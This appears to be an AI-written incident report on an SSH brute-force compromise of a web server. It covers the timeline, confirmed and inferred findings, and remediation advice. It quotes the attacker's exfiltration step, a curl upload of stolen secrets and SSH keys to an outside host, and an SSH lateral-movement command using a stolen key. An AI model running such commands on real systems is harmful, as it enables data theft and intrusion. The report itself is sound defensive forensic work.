All claims accepted. Here is the final report.

---

# Incident Report — web01 Compromise

## Summary

The Ubuntu web server `web01` was compromised on **April 13 at 02:13 UTC** via an SSH brute force attack. The attacker exfiltrated application secrets, configuration files, and SSH keys, then attempted lateral movement to an internal host. No persistent backdoors were installed — this was a smash-and-grab operation.

## Timeline of Events

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 | Brute force begins — 46 failed SSH password attempts against `deploy` from `198.51.100.147` |
| 02:13:15 | Last failed attempt |
| 02:13:22 | **Successful password login** as `deploy` from `198.51.100.147` (auth.log line 271) |
| 02:13–02:37 | Attacker conducts recon (`id`, `uname -a`, `cat /etc/passwd`), reads app secrets, stages and exfiltrates data, attempts lateral movement |
| 02:37:42 | Attacker session closes |

## Findings

### 1. Initial Access: SSH Brute Force — CONFIRMED
**Confidence: High** — directly observed in auth.log lines 225–271.

46 failed password attempts against `deploy` from `198.51.100.147` in ~2 minutes (one every ~3 seconds across rotating source ports), consistent with automated credential stuffing. The attack succeeded on the 47th attempt. This was the only password-based login in the entire log — all legitimate users (alice, bob, deploy) authenticated via publickey from internal 10.20.0.x addresses. The attack occurred at 02:11 AM, suggesting the attacker chose an off-hours window.

### 2. Data Exfiltration — CONFIRMED
**Confidence: High** — directly observed in deploy's `.bash_history` lines 18–21.

The attacker stole three categories of data:
- **`/var/www/shop/.env`** — Laravel environment file containing database credentials, API keys, and application secrets
- **`/var/www/shop/config/`** — application configuration directory
- **`/home/deploy/.ssh/`** — deploy user's SSH keys (private key included)

The data was archived to a hidden file (`/tmp/.c.tgz`), uploaded to the attacker's server (`http://198.51.100.147:8000/u`) via `curl -T`, then the archive was deleted (`rm -f /tmp/.c.tgz`).

### 3. Lateral Movement Attempt — INFERENCE
**Confidence: Medium** — command in bash history (line 23), but outcome cannot be determined from this host alone.

The attacker ran `ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'`. This used the deploy user's SSH private key (which the attacker also exfiltrated) to probe an internal host. Whether the connection succeeded requires investigation of `10.20.0.31`.

### 4. No Privilege Escalation — CONFIRMED
**Confidence: High** — verified via auth.log sudo audit.

The attacker did not escalate to root. The only 4 sudo commands in the log were by `alice` for routine sysadmin tasks (apt-get update, tail nginx logs), all from internal IPs.

### 5. No Persistence Established — CONFIRMED
**Confidence: High** — filesystem persistence scan returned clean; no account creation events in auth.log.

No malicious cron jobs, systemd units, SSH authorized_keys backdoors, shell init modifications, LD_PRELOAD hijacking, modified rc.local, or backdoor accounts were found. `/etc/passwd` contains only expected accounts (root, daemon, www-data, sshd, alice, bob, deploy).

## Attacker Profile

- **Source IP**: `198.51.100.147` (not found in threat intel cache; also served as the exfiltration endpoint on port 8000)
- **Targeted account**: `deploy` (a service account with a guessable name)
- **Technique**: Automated SSH brute force → recon → data theft → lateral movement probe
- **Sophistication**: Low-to-moderate. Used hidden filenames (`/tmp/.c.tgz`) and cleanup (`rm -f`), but left bash history intact and did not install persistence

## Immediate Recommendations

1. **Rotate all credentials** in `/var/www/shop/.env` (database passwords, API keys, app secrets) — these are confirmed compromised
2. **Revoke and regenerate** deploy's SSH key pair (`id_ed25519`) on all hosts where it was authorized, including `10.20.0.31`
3. **Investigate 10.20.0.31** for signs of compromise via the deploy account
4. **Reset the deploy account password** and enforce key-only SSH authentication
5. **Disable SSH password authentication** server-wide (`PasswordAuthentication no` in sshd_config)
6. **Implement fail2ban** or equivalent rate-limiting on SSH
7. **Review whether the deploy account needs an interactive shell** — if it's only used for CI/CD, restrict it to forced commands